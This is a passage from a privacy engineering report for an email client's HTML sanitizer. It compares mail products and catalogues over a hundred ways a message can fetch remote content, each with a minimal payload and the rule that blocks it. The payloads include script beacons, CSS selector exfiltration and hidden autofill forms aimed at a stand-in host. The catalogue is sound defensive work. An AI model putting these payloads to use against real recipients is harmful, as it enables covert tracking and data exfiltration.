| **Simplify** (Gmail) | n/a | Tracker list of about 176 services and 260 patterns, BSD-3-Clause; reused by MailTrackerBlocker and Twobird | Last commit 2022-02-11 | n/a | [V `$T/fetch/lists/simplify.js`, README, LICENSE] |

What follows from the comparison:

1. **Only fetching at a time unrelated to opening defeats open tracking.** Apple (delivery, relays)
   and Proton (delivery, proxy) do it; Gmail, Fastmail, HEY and Outlook.com proxy at open and so
   hide the reader's address but not the open. Kin's R4 forbids an unapproved fetch, so Kin can only
   fetch early for senders the user already approved (D7).
2. **Everyone relies on one filter.** Thunderbird is the only one with a network-level hook, and it
   still collected six remote-content CVEs from paths that bypassed the hook (compose, quoting,
   external attachments, decrypted parts). Kin's equivalent of the hook is "the frame has no network
   at all" plus "the tree has no URLs".
3. **Trust keyed on the From address is spoofable.** Thunderbird (`ExtractEmail(EncodedHeader(author))`, line 86), Tuta and
   mailbox.org key on the address; none of the pages read ties "always load" to DMARC. Kin does
   (D10).
4. **Naming trackers makes the protection visible** (HEY, Proton's badge, MailTrackerBlocker's ⓧ),
   and costs nothing if the report is a by-product of sanitizing.
5. **Link cleaning is rare and partial** (Proton web only; Trocker's bypasser jumps to the original
   target when it can and otherwise warns); none of the products documents showing the unwrapped
   destination before the user follows a link. Kin's link gate does (D11).
6. **Sender-encrypted mail is where blocking fails silently.** Proton does not scan PGP mail from
   outside; EFAIL found that three of 48 clients stopped blocking remote content when the HTML was
   encrypted, and CSS `url()` bypassed blocking in 11 [V `$T/fetch/efail/efail.txt`, USENIX Security
   2018, §7]. Kin's sanitizer runs in the client on decrypted parts with the same rules.

---

## 3. The catalogue: every way a message can call out

### 3.1 The 136 measured vectors

Columns C0, C1, C3, C6 are the configurations of section 1.1 (no protection; sandbox; sandbox +
CSP; scripted frame + CSP fed by `innerHTML`). R request, C TCP connect only, D DNS lookup only, ·
nothing [M]. "ammonia": a = leaked through `Builder::default()` output, m = leaked through the
mail-style configuration [M]. "Rule" and "Expected output" are the specification for `kin-sanitizer`
from `$T/scripts/expected.py` [A], with the notation: `IMG[r1]` an image placeholder whose URL exists
only in the remote-reference table; `BG[r1]` an element whose CSS image is recorded, not emitted;
`GATE` an anchor that carries only a link-table index; `-` nothing emitted. Examples use
`https://t.example/p` where the run used the per-vector canary URL.

Four refinements to `expected.py` adopted by this report:

1. **h48 `<noscript>`**: parse with scripting **disabled** (`TreeBuilderOpts { scripting_enabled:
   false, .. }`) and unwrap `noscript`, sanitizing its children like any content. A mail client never
   runs script, so this is what the author intended a script-less reader to see; it is safe because
   nothing downstream re-parses. Expected output becomes `IMG[r1]`.
2. **URL resolution is browser-equivalent.** Every URL is parsed by the WHATWG parser (`url` 2.5.9)
   against a synthetic base `https://thismessage.invalid/`, after RFC 2557 §5 base selection (a
   `<base href>` or a `Content-Location` with an absolute `http(s)` URI becomes the base for
   *recording*, never for emitting). Results on host `thismessage.invalid` are part references;
   anything else is remote. So u06 (`/\host/...`) is recorded as remote `https://host/...` like u01,
   and h34 (`<base href>` + relative `img`) yields `IMG[r1]` for the base-resolved URL, which then
   loads after approval instead of breaking.
3. **Hover-only colour rules may stay.** Dynamic pseudo-classes are dropped only from rules whose
   declarations contain an image (c26, c27); `a:hover{color:...}` is harmless in a frame that cannot
   fetch, and common in mail.
4. **`srcset` and `<picture>`: record every candidate, fetch one chosen deterministically** (the
   `img src` fallback, else the first candidate), so an approved fetch reveals nothing about viewport,
   pixel density, theme or codec support (h66 and h67 measured these as fingerprints: run 3 fetched
   `?w=320` and `?avif`). CSS images under `@media` conditions are fetched unconditionally or not at
   all (c23).

**HTML elements and attributes**

| ID | Vector | Minimal example | Trigger | C0 | C1 | C3 | C6 | ammonia | Rule in kin-sanitizer | Expected output |
|---|---|---|---|---|---|---|---|---|---|---|
| h01 | img src | `<img src="https://t.example/p">` | auto | R | R | · | · | a | img: URL attribute never emitted | `IMG[r1]` |
| h02 | img srcset | `<img srcset="https://t.example/p 1x, https://t.example/p?2 2x">` | auto | R | R | · | · | m | srcset parsed, every candidate recorded, attribute dropped | `IMG[r1,r2]` |
| h03 | picture/source srcset | `<picture><source srcset="https://t.example/p"><img alt="x"></picture>` | auto | R | R | · | · | · | picture/source unwrapped, candidates recorded | `IMG[r1]` |
| h04 | img lowsrc | `<img lowsrc="https://t.example/p">` | inert | · | · | · | · | · | unknown attribute dropped | `<img>` (no ref) |
| h05 | img dynsrc | `<img dynsrc="https://t.example/p">` | inert | · | · | · | · | · | unknown attribute dropped | `<img>` (no ref) |
| h06 | body background | `<body background="https://t.example/p">x</body>` | auto | R | R | · | · | · | body attributes mapped to wrapper div; background recorded | `<div>x</div>` + `BG[r1]` |
| h07 | table background | `<table background="https://t.example/p"><tr><td>x</td></tr></table>` | auto | R | R | · | · | m | legacy background attr recorded, dropped | `<table>…` + `BG[r1]` |
| h08 | td background | `<table><tr><td background="https://t.example/p">x</td></tr></table>` | auto | R | R | · | · | m | legacy background attr recorded, dropped | `<td>x</td>` + `BG[r1]` |
| h09 | input type=image | `<input type="image" src="https://t.example/p">` | auto | R | R | · | · | · | input not on allowlist: dropped | - |
| h10 | image element alias | `<image src="https://t.example/p">` | auto | R | R | · | · | a | parser already yields img; same as h01 | `IMG[r1]` |
| h11 | video src | `<video src="https://t.example/p" autoplay muted></video>` | auto | R | R | · | · | · | video dropped with content | - (media ref listed in report) |
| h12 | video poster | `<video poster="https://t.example/p"></video>` | auto | R | R | · | · | · | video dropped with content | - |
| h13 | audio src | `<audio src="https://t.example/p" autoplay></audio>` | auto | R | R | · | · | · | audio dropped with content | - |
| h14 | video > source | `<video autoplay muted><source src="https://t.example/p"></video>` | auto | R | R | · | · | · | video dropped with content | - |
| h15 | video > track | `<video><track default kind="subtitles" src="https://t.example/p"></video>` | auto | · | · | · | · | · | video dropped with content | - |
| h16 | iframe src | `<iframe src="https://t.example/p"></iframe>` | auto | R | R | C | C | · | iframe dropped with content | - |
| h17 | iframe srcdoc nested img | `<iframe srcdoc="&lt;img src=&quot;https://t.example/p&quot;&gt;"></iframe>` | auto | R | R | · | · | · | iframe dropped; srcdoc never parsed | - |
| h18 | frameset/frame | `<frameset><frame src="https://t.example/p"></frameset>` | auto | R | R | C | · | · | frameset/frame dropped | - |
| h19 | object data | `<object data="https://t.example/p"></object>` | auto | R | R | · | · | · | object dropped with content | - |
| h20 | embed src | `<embed src="https://t.example/p">` | auto | R | R | · | · | · | embed dropped | - |
| h21 | applet codebase | `<applet code="x" codebase="https://t.example/p"></applet>` | inert | · | · | · | · | · | applet dropped with content | - |
| h22 | object codebase | `<object codebase="https://t.example/p/" data="x.png"></object>` | auto | · | · | · | · | · | object dropped with content | - |
| h23 | link rel=stylesheet | `<link rel="stylesheet" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped (all rel values) | - |
| h24 | link rel=preload | `<link rel="preload" as="image" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h25 | link rel=prefetch | `<link rel="prefetch" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h26 | link rel=dns-prefetch | `<link rel="dns-prefetch" href="//t.example/p">` | auto | D | D | D | D | · | link dropped | - |
| h27 | link rel=preconnect | `<link rel="preconnect" href="https://t.example">` | auto | C | C | C | C | · | link dropped | - |
| h28 | link rel=prerender | `<link rel="prerender" href="https://t.example/p">` | auto | R | R | R | R | · | link dropped | - |
| h29 | link rel=modulepreload | `<link rel="modulepreload" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h30 | link rel=icon | `<link rel="icon" href="https://t.example/p">` | auto | · | · | · | · | · | link dropped | - |
| h31 | link rel=manifest | `<link rel="manifest" href="https://t.example/p">` | auto | · | · | · | · | · | link dropped | - |
| h32 | meta refresh | `<meta http-equiv="refresh" content="0; url=https://t.example/p">` | auto | R | · | · | R | · | meta dropped (all http-equiv) | - |
| h33 | meta dns-prefetch on + a href | `<meta http-equiv="x-dns-prefetch-control" content="on"><a href="https://t.example/p">x</a>` | auto | · | · | · | · | · | meta dropped; href goes to gate | `<a GATE>x</a>` |
| h34 | base href + relative img | `<base href="https://t.example/p/"><img src="rel.png">` | auto | R | R | · | · | · | base dropped; relative URL has no base, so it is not a remote ref | `<img>` (no ref) |
| h35 | html manifest | `<html manifest="https://t.example/p"><body>x</body></html>` | inert | · | · | · | · | · | html element attributes dropped | `x` |
| h36 | script src | `<script src="https://t.example/p"></script>` | auto | R | R | · | · | · | script dropped with content | - |
| h37 | inline script beacon | `<script>new Image().src="https://t.example/p"</script>` | auto | R | · | · | · | · | script dropped with content | - |
| h38 | event handler attribute | `<img src="x:" onerror="new Image().src='https://t.example/p'">` | auto | R | · | · | · | · | on* attributes never on allowlist; x: scheme dropped | `<img>` |
| h39 | svg onload | `<svg onload="new Image().src='https://t.example/p'"></svg>` | auto | R | · | · | · | · | svg dropped with content | - |
| h40 | javascript: URL in iframe | `<iframe src="javascript:new Image().src='https://t.example/p';void 0"></iframe>` | auto | R | · | · | · | · | iframe dropped | - |
| h41 | form action | `<form action="https://t.example/p"><input name="q" value="1"><input type="submit"></form>` | click | · | · | · | · | · | form unwrapped, inputs dropped | - |
| h42 | button formaction | `<form><button formaction="https://t.example/p">go</button></form>` | click | · | · | · | · | · | form unwrapped, button dropped | `go` |
| h43 | a ping | `<a href="#x" ping="https://t.example/p">x</a>` | click | · | · | · | · | · | ping dropped; fragment-only href kept local | `<a>x</a>` |
| h44 | a href tracked link | `<a href="https://t.example/p?utm_source=x&mc_eid=TOKEN">x</a>` | click | · | · | · | · | · | href to gate; tracking params stripped for display and navigation | `<a GATE>x</a>` (cleaned: no utm_source, mc_eid) |
| h45 | area href | `<map name="m"><area shape="rect" coords="0,0,9,9" href="https://t.example/p"></map>` | click | · | · | · | · | · | map/area dropped (usemap is not kept) | - |
| h46 | bgsound src | `<bgsound src="https://t.example/p">` | inert | · | · | · | · | · | unknown element unwrapped, attributes gone | - |
| h47 | img loading=lazy far below | `<div style="height:5000px"></div><img loading="lazy" src="https://t.example/p">` | auto | R | R | · | · | a | loading attribute dropped; img as h01 | `<div></div>IMG[r1]` |
| h48 | noscript img | `<noscript><img src="https://t.example/p"></noscript>` | auto | · | R | · | · | · | noscript dropped with content (parsed with scripting ON, so content is text) | - |
| h49 | template img | `<template><img src="https://t.example/p"></template>` | inert | · | · | · | · | · | template dropped with content | - |
| h50 | empty comment trick | `<!--><img src="https://t.example/p">-->` | auto | R | R | · | · | a | comments never emitted; img as h01 | `IMG[r1]` + text `-->` |
| h51 | conditional comment | `<!--[if !mso]><!--><img src="https://t.example/p"><!--<![endif]-->` | auto | R | R | · | · | a | comments never emitted; img as h01 | `IMG[r1]` |
| h52 | table foster parenting | `<table><img src="https://t.example/p"></table>` | auto | R | R | · | · | a | tree is already foster-parented; img as h01 | `IMG[r1]<table></table>` |
| h53 | select child img | `<select><img src="https://t.example/p"></select>` | auto | R | R | · | · | a | select dropped with content | - |
| h54 | title rawtext | `<title><img src="https://t.example/p"></title>` | inert | · | · | · | · | · | title dropped with content | - |
| h55 | style rawtext breakout | `<style><!--</style><img src="https://t.example/p">--></style>` | auto | R | R | · | · | a | style text goes to the CSS sanitizer (nothing valid left); img as h01 | `IMG[r1]` + text `-->` |
| h57 | link rel=next | `<link rel="next" href="https://t.example/p">` | auto | · | · | · | · | · | link dropped | - |
| h58 | link rel=compression-dictionary | `<link rel="compression-dictionary" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h59 | link rel=preload as=fetch | `<link rel="preload" as="fetch" crossorigin href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h60 | speculationrules prefetch | `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["https://t.example/p"],"eagerness":"immediate"}]}</script>` | auto | · | · | · | · | · | script dropped (any type) | - |
| h61 | speculationrules prerender | `<script type="speculationrules">{"prerender":[{"source":"list","urls":["https://t.example/p"],"eagerness":"immediate"}]}</script>` | auto | · | · | · | · | · | script dropped (any type) | - |
| h62 | img attributionsrc | `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" attributionsrc="https://t.example/p">` | auto | · | · | · | · | · | attributionsrc not on allowlist; data: image kept | `<img src=data:…>` |
| h63 | link rel=prerender in body | `<p>x</p><link rel="prerender" href="https://t.example/p">` | auto | · | · | · | · | · | link dropped | `<p>x</p>` |
| h64 | link rel=dns-prefetch+preconnect | `<link rel="dns-prefetch preconnect" href="https://t.example/p">` | auto | C | C | C | C | · | link dropped | - |
| h65 | link rel=alternate stylesheet | `<link rel="alternate stylesheet" title="t" href="https://t.example/p">` | auto | R | R | · | · | · | link dropped | - |
| h66 | img sizes/srcset width candidates | `<img sizes="100vw" srcset="https://t.example/p?w=320 320w, https://t.example/p?w=1280 1280w, https://t.example/p?w=2560 2560w">` | auto | R | R | · | · | m | srcset/sizes dropped, all candidates recorded | `IMG[r1,r2,r3]` |
| h67 | picture source media/type | `<picture><source media="(prefers-color-scheme: dark)" srcset="https://t.example/p?dark"><source type="image/avif" srcset="https://t.example/p?avif"><img src="https://t.example/p?fallback"></picture>` | auto | R | R | · | · | a | picture/source unwrapped, all candidates recorded | `IMG[r1,r2,r3]` |

**URL obfuscation**

| ID | Vector | Minimal example | Trigger | C0 | C1 | C3 | C6 | ammonia | Rule in kin-sanitizer | Expected output |
|---|---|---|---|---|---|---|---|---|---|---|
| u01 | protocol-relative | `<img src="//t.example/p">` | auto | R | R | · | · | a | protocol-relative resolves against no base: treated as remote https | `IMG[r1]` |
| u02 | tab inside scheme | `<img src="ht&#9;tp://t.example/h/p">` | auto | R | R | · | · | a | URL parsed by the WHATWG parser (tab stripped): remote | `IMG[r1]` |
| u03 | leading whitespace/control | `<img src=" &#10;&#1;https://t.example/p">` | auto | R | R | · | · | a | leading C0/space stripped by the URL parser: remote | `IMG[r1]` |
| u04 | backslashes | `<img src="http:\\t.example\h\p">` | auto | R | R | · | · | a | backslashes are slashes for special schemes: remote | `IMG[r1]` |
| u05 | single slash | `<img src="http:/t.example/h/p">` | auto | · | · | · | · | · | http:/host is absolute against a non-http base: remote | `IMG[r1]` |
| u06 | slash-backslash relative | `<img src="/\t.example/h/p">` | auto | R | R | · | · | a | /\host is scheme-relative: no base, dropped | `<img>` (no ref) |
| u07 | uppercase scheme | `<img src="HTTP://t.example/h/p">` | auto | R | R | · | · | a | scheme lower-cased by the URL parser: remote | `IMG[r1]` |
| u08 | data: SVG with external image | `<img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cimage href='https://t.example/p' width='9' height='9'/%3E%3C/svg%3E">` | inert | · | · | · | · | · | data: allowed only for raster types (gif/png/jpeg/webp/avif); svg+xml dropped | `<img>` (no ref) |
| u09 | entity-encoded scheme | `<img src="&#104;&#116;&#116;&#112;&#58;//t.example/h/p">` | auto | R | R | · | · | a | entities decoded by the HTML parser before filtering: remote | `IMG[r1]` |

**CSS**

| ID | Vector | Minimal example | Trigger | C0 | C1 | C3 | C6 | ammonia | Rule in kin-sanitizer | Expected output |
|---|---|---|---|---|---|---|---|---|---|---|
| c01 | style attr background-image | `<div style="background-image:url(https://t.example/p)">x</div>` | auto | R | R | · | · | · | url() only via the image grammar: recorded, declaration dropped | `<div>x</div>` + `BG[r1]` |
| c02 | style attr background shorthand | `<div style="background:#aaa url('https://t.example/p')">x</div>` | auto | R | R | · | · | · | shorthand split: colour kept, image recorded | `<div style="background-color:#aaa">x</div>` + `BG[r1]` |
| c03 | style block background | `<style>body{background:url("https://t.example/p")}</style>` | auto | R | R | · | · | · | style block parsed; rule kept without the image | `BG[r1]` on scoped body wrapper |
| c04 | @import url() | `<style>@import url("https://t.example/p");</style>` | auto | R | R | · | · | · | @import dropped | - |
| c05 | @import string | `<style>@import "https://t.example/p";</style>` | auto | R | R | · | · | · | @import dropped | - |
| c06 | @font-face src | `<style>@font-face{font-family:kx;src:url("https://t.example/p")}</style><p style="font-family:kx">x</p>` | auto | R | R | · | · | · | @font-face dropped; font-family falls back | `<p style="font-family:kx">x</p>` |
| c07 | list-style-image | `<ul style="list-style-image:url(https://t.example/p)"><li>x</li></ul>` | auto | R | R | · | · | · | list-style-image not on property allowlist | `<ul><li>x</li></ul>` |
| c08 | list-style shorthand | `<ul style="list-style:url(https://t.example/p)"><li>x</li></ul>` | auto | R | R | · | · | · | list-style: url component rejected, declaration dropped | `<ul><li>x</li></ul>` |
| c09 | border-image | `<div style="border:9px solid;border-image:url(https://t.example/p) 30">x</div>` | auto | R | R | · | · | · | border-image not on allowlist; border kept | `<div style="border:9px solid">x</div>` |
| c10 | border-image-source | `<div style="border:9px solid;border-image-source:url(https://t.example/p)">x</div>` | auto | R | R | · | · | · | border-image-source not on allowlist | `<div style="border:9px solid">x</div>` |
| c11 | cursor | `<div style="cursor:url(https://t.example/p),auto">x</div>` | auto | R | R | · | · | · | cursor not on allowlist | `<div>x</div>` |
| c12 | content url | `<style>p.k::before{content:url("https://t.example/p")}</style><p class="k">x</p>` | auto | R | R | · | · | · | content not on allowlist; pseudo-elements dropped | `<p class=…>x</p>` |
| c13 | mask-image | `<div style="-webkit-mask-image:url(https://t.example/p);mask-image:url(https://t.example/p)">x</div>` | auto | R | R | · | · | · | mask-image not on allowlist | `<div>x</div>` |
| c14 | filter url | `<div style="filter:url(https://t.example/p#f)">x</div>` | auto | · | · | · | · | · | filter not on allowlist | `<div>x</div>` |
| c15 | shape-outside | `<div style="float:left;width:50px;height:50px;shape-outside:url(https://t.example/p)"></div>` | auto | R | R | · | · | · | shape-outside not on allowlist | `<div style="float:left;width:50px;height:50px"></div>` |
| c16 | image-set(url()) | `<div style="background-image:-webkit-image-set(url(https://t.example/p) 1x);background-image:image-set(url(https://t.example/p) 1x)">x</div>` | auto | R | R | · | · | m | function allowlist: image-set rejected | `<div>x</div>` |
| c17 | image-set(string) | `<div style="background-image:image-set('https://t.example/p' 1x)">x</div>` | auto | R | R | · | · | m | function allowlist: image-set rejected (string form too) | `<div>x</div>` |
| c18 | cross-fade | `<div style="background-image:-webkit-cross-fade(url(https://t.example/p),url(https://t.example/p?b),50%)">x</div>` | auto | R | R | · | · | m | function allowlist: cross-fade rejected | `<div>x</div>` |
| c19 | clip-path url | `<div style="clip-path:url(https://t.example/p#c)">x</div>` | auto | R | R | · | · | · | clip-path not on allowlist | `<div>x</div>` |
| c20 | @media conditional | `<style>@media (min-width:1px){body{background:url("https://t.example/p")}}</style>` | auto | R | R | · | · | · | @media kept with allowed features only; image recorded once | `BG[r1]` |
| c21 | @supports conditional | `<style>@supports (display:grid){body{background:url("https://t.example/p")}}</style>` | auto | R | R | · | · | · | @supports dropped | - |
| c22 | @container conditional | `<style>.c{container-type:inline-size}@container (min-width:1px){.i{background:url("https://t.example/p")}}</style><div class="c"><div class="i">x</div></div>` | auto | R | R | · | · | · | @container dropped; container-type not on allowlist | `<div class=…><div class=…>x</div></div>` |
| c23 | prefers-color-scheme fingerprint | `<style>@media (prefers-color-scheme:light){body{background:url("https://t.example/p?light")}}@media (prefers-color-scheme:dark){body{background:url("https://t.example/p?dark")}}</style>` | auto | R | R | · | · | · | prefers-color-scheme allowed as a feature, but images are recorded and never conditional | `BG[r1,r2]` (both fetched or neither) |
| c24 | attribute selector exfiltration | `<style>a[href^="http://secret"]{background:url("https://t.example/p")}</style><a href="http://secret.invalid/">x</a>` | auto | R | R | · | · | · | attribute selectors allowed only for class/id/dir/lang/align…; href selectors dropped | `<a GATE>x</a>` |
| c25 | animation as timer (2 s) | `<style>@keyframes k{0%,99%{background-image:none}100%{background-image:url("https://t.example/p")}}div.t{animation:k 2s steps(1,end) forwards}</style><div class="t">x</div>` | timer | R | R | · | · | · | @keyframes, animation*, transition* dropped | `<div class=…>x</div>` |
| c26 | :hover | `<style>div.h:hover{background:url("https://t.example/p")}</style><div class="h">x</div>` | hover | · | · | · | · | · | dynamic pseudo-classes dropped from selectors (rule removed) | `<div class=…>x</div>` |
| c27 | :checked / :focus-within / :active | `<style>input:checked+b{background:url("https://t.example/p")}form:focus-within{background:url("https://t.example/p?f")}a:active{background:url("https://t.example/p?a")}</style><input type="checkbox"><b>x</b>` | click | · | · | · | · | · | dynamic pseudo-classes dropped; input dropped | `<b>x</b>` |
| c28 | escaped url ident | `<div style="background-image:\75\72\6c(https://t.example/p)">x</div>` | auto | R | R | · | · | · | tokenizer unescapes: same as c01 | `BG[r1]` |
| c29 | uppercase URL() | `<div style="background-image:URL(https://t.example/p)">x</div>` | auto | R | R | · | · | · | case-insensitive: same as c01 | `BG[r1]` |
| c30 | comment inside url ident | `<div style="background-image:u/**/rl(https://t.example/p)">x</div>` | inert | · | · | · | · | · | invalid declaration dropped | `<div>x</div>` |
| c31 | entity-encoded url() | `<div style="background-image:&#117;&#114;&#108;&#40;https://t.example/p&#41;">x</div>` | auto | R | R | · | · | · | entities decoded before CSS parsing: same as c01 | `BG[r1]` |
| c32 | var() indirection | `<div style="--u:url(https://t.example/p);background-image:var(--u)">x</div>` | auto | R | R | · | · | · | custom properties and var() dropped | `<div>x</div>` |
| c33 | unclosed url( | `<div style="background-image:url(https://t.example/p">x</div>` | auto | R | R | · | · | · | EOF-terminated url token is still a url token: same as c01 | `BG[r1]` |
| c34 | @import inside svg style | `<svg><style>@import url("https://t.example/p");</style></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| c35 | @media print | `<style>@media print{body{background:url("https://t.example/p")}}</style>` | print | · | · | · | · | · | @media print dropped | - |
| c36 | escaped property name | `<div style="b\61 ckground-image:url(https://t.example/p)">x</div>` | auto | R | R | · | · | · | tokenizer unescapes property name: same as c01 | `BG[r1]` |
| c37 | @import with media | `<style>@import url("https://t.example/p") screen;</style>` | auto | R | R | · | · | · | @import dropped | - |
| c38 | :has() conditional | `<style>p:has(b){background:url("https://t.example/p")}</style><p><b>x</b></p>` | auto | R | R | · | · | · | :has() dropped from selectors (rule removed) | `<p><b>x</b></p>` |
| c39 | @font-face unicode-range | `<style>@font-face{font-family:ky;src:url("https://t.example/p");unicode-range:U+0041}</style><p style="font-family:ky">A</p>` | auto | R | R | · | · | · | @font-face dropped | `<p style="font-family:ky">A</p>` |
| c40 | @font-face local() probe | `<style>@font-face{font-family:kz;src:local("No Such Font 1234"),url("https://t.example/p")}</style><p style="font-family:kz">x</p>` | auto | R | R | · | · | · | @font-face dropped | `<p style="font-family:kz">x</p>` |
| c41 | scroll-driven animation | `<style>@keyframes s{from{background-image:none}to{background-image:url("https://t.example/p")}}div.s{animation:s linear both;animation-timeline:scroll(root)}</style><div class="s" style="height:4000px">x</div>` | scroll | · | · | · | · | · | @keyframes, animation-timeline dropped | `<div class=… style="height:4000px">x</div>` |

**SVG**

| ID | Vector | Minimal example | Trigger | C0 | C1 | C3 | C6 | ammonia | Rule in kin-sanitizer | Expected output |
|---|---|---|---|---|---|---|---|---|---|---|
| s01 | svg image href | `<svg width="9" height="9"><image href="https://t.example/p" width="9" height="9"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s02 | svg image xlink:href | `<svg width="9" height="9" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="https://t.example/p" width="9" height="9"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s03 | svg use external | `<svg width="9" height="9"><use href="https://t.example/p#a"/></svg>` | auto | · | · | · | · | · | svg dropped with content | - |
| s04 | svg feImage | `<svg width="9" height="9"><filter id="f"><feImage href="https://t.example/p"/></filter><rect width="9" height="9" filter="url(#f)"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s05 | svg foreignObject img | `<svg width="9" height="9"><foreignObject width="9" height="9"><img src="https://t.example/p"></foreignObject></svg>` | auto | R | R | · | · | · | svg dropped with content, foreignObject included | - |
| s06 | svg script href | `<svg><script href="https://t.example/p"></script></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s07 | svg animate href | `<svg width="9" height="9"><image width="9" height="9"><animate attributeName="href" values="https://t.example/p" begin="0s" dur="1s" fill="freeze"/></image></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s08 | svg set href | `<svg width="9" height="9"><image width="9" height="9"><set attributeName="href" to="https://t.example/p" begin="0s"/></image></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s09 | svg fill FuncIRI | `<svg width="9" height="9"><rect width="9" height="9" fill="url(https://t.example/p#p)"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s10 | svg filter FuncIRI | `<svg width="9" height="9"><rect width="9" height="9" filter="url(https://t.example/p#f)"/></svg>` | auto | · | · | · | · | · | svg dropped with content | - |
| s11 | svg mask FuncIRI | `<svg width="9" height="9"><rect width="9" height="9" mask="url(https://t.example/p#m)"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s12 | svg animate fill FuncIRI | `<svg width="9" height="9"><rect width="9" height="9"><animate attributeName="fill" values="url(https://t.example/p#p)" begin="0s" dur="1s" fill="freeze"/></rect></svg>` | auto | · | · | · | · | · | svg dropped with content | - |
| s13 | svg cursor attr | `<svg width="9" height="9"><rect width="9" height="9" cursor="url(https://t.example/p),auto"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s14 | svg style attr background | `<svg width="9" height="9"><rect width="9" height="9" style="fill:url(https://t.example/p#p)"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |
| s15 | svg a href | `<svg width="9" height="9"><a href="https://t.example/p"><rect width="9" height="9"/></a></svg>` | click | · | · | · | · | · | svg dropped with content | - |
| s16 | svg animate style | `<svg width="9" height="9"><rect width="9" height="9"><animate attributeName="style" values="background:url(https://t.example/p)" begin="0s" dur="1s" fill="freeze"/></rect></svg>` | auto | · | · | · | · | · | svg dropped with content | - |
| s17 | svg pattern image | `<svg width="9" height="9"><defs><pattern id="p" width="9" height="9" patternUnits="userSpaceOnUse"><image href="https://t.example/p" width="9" height="9"/></pattern></defs><rect width="9" height="9" fill="url(#p)"/></svg>` | auto | R | R | · | · | · | svg dropped with content | - |

**MathML**

| ID | Vector | Minimal example | Trigger | C0 | C1 | C3 | C6 | ammonia | Rule in kin-sanitizer | Expected output |
|---|---|---|---|---|---|---|---|---|---|---|
| m01 | math annotation-xml img | `<math><annotation-xml encoding="text/html"><img src="https://t.example/p"></annotation-xml></math>` | auto | R | R | · | · | · | math dropped with content | - |
| m02 | math mglyph src | `<math><mglyph src="https://t.example/p"/></math>` | inert | · | · | · | · | · | math dropped with content | - |
| m03 | math href | `<math href="https://t.example/p"><mtext>x</mtext></math>` | click | · | · | · | · | · | math dropped with content | - |

### 3.2 Vectors outside the per-frame corpus

These need interaction, live in other MIME parts, or concern the code around the renderer. Each gets
a corpus entry in the test plan (section 8.1).

| # | Vector | Minimal example | What it leaks | Countermeasure |
|---|---|---|---|---|
| X1 | Sender `<meta>` other than refresh | `<meta name="referrer" content="unsafe-url">`, `<meta http-equiv="origin-trial" content="…">`, `<meta http-equiv="Content-Security-Policy" content="…; report-uri https://t.example/r">` | Full-URL Referer on any later request; enabling an experimental feature; violation reports to the sender (the CSP spec excludes `report-uri` from meta, [V csp3-ed.txt:795-806], an engine bug would not) | No `meta` element in the tree; Kin's own `Referrer-Policy: no-referrer` header on the frame |
| X2 | Forms and autofill | `<form action="https://t.example/f"><input name="e" autocomplete="email" style="opacity:0"><button>Continue</button></form>` | On a click, what browser autofill put into hidden fields | No `form`, `input`, `button`, `select`, `textarea`, `option` in the tree (text of `textarea` kept as text); sandbox without `allow-forms`; `form-action 'none'` |
| X3 | Automatic form submission | `<form id=f action=…><input autofocus onfocus="f.submit()">` | Everything, without a click | Needs script: no script element, no event-handler attribute exists in the tree, and the frame CSP allows only the bootstrap's hash |
| X4 | Click-tracking redirectors | Amazon SES `https://<redirect-domain>/CL0/<percent-encoded destination>/<index>/<messageId>/<hmac>` [V docs.aws.amazon.com/ses …/configure-custom-open-click-domains]; Mailchimp `*.list-manage.com/track/click?u=…&id=…&e=…` [R]; SendGrid `…/ls/click?upn=…` [R]; Mailgun `email.<domain>/c/…` (prefix "email" by default [V Mailgun domains API]); Google `www.google.com/url?q=` [R]; Microsoft Safe Links `*.safelinks.protection.outlook.com/?url=` [R]; Proofpoint `urldefense.com/v3/__<url>__;…` [R] | The click, the time, the recipient token, the reader's IP and browser | Link gate (7.7): unwrap locally when the destination is embedded (SES `CL0`/`CL1`, Google, Safe Links, Proofpoint v3), else show the wrapper host and offer "open anyway" |
| X5 | Tracking parameters on links | `https://shop.example/p?utm_source=x&utm_campaign=y&mc_eid=TOKEN&gclid=…&_hsenc=…&mkt_tok=…` | Campaign attribution, recipient identity | Strip by list (DuckDuckGo `trackingParameters`, 25 names, Apache-2.0; Firefox query stripping, 22 names) plus `utm_*`; shown in the per-message report (section 6) |
| X6 | `ping` | `<a href="#" ping="https://t.example/p">` (h43) | A POST on click | Attribute never emitted |
| X7 | AMP for Email | `Content-Type: text/x-amp-html` part with `<amp-img src>`, `<amp-list src="https://t.example/list">`, `<amp-form action-xhr>` | XHR to the sender at open (with the `AMP-Email-Sender` header) [R] | Never render the `text/x-amp-html` alternative; choose `text/html` or `text/plain`; `amp-*` elements in `text/html` are dropped like any unknown element |
| X8 | Calendar invitations | `ATTACH;FMTTYPE=image/png:https://t.example/a.png`, `IMAGE;VALUE=URI;DISPLAY=BADGE:https://…` and `CONFERENCE;VALUE=URI:…` (RFC 7986), `URL:`, `X-ALT-DESC;FMTTYPE=text/html:<html>…` | Fetches at display; XSS through the HTML description (Zimbra CVE-2024-27443 "CalendarInvite", CVE-2025-27915 ICS `<details ontoggle>`, both CISA KEV [V NVD]) | Parse iCalendar; never dereference URIs; HTML descriptions through `kin-sanitizer` into the same frame type; images only after approval through the proxy; iTIP replies (RSVP) only on user action, since a reply also says "opened" |
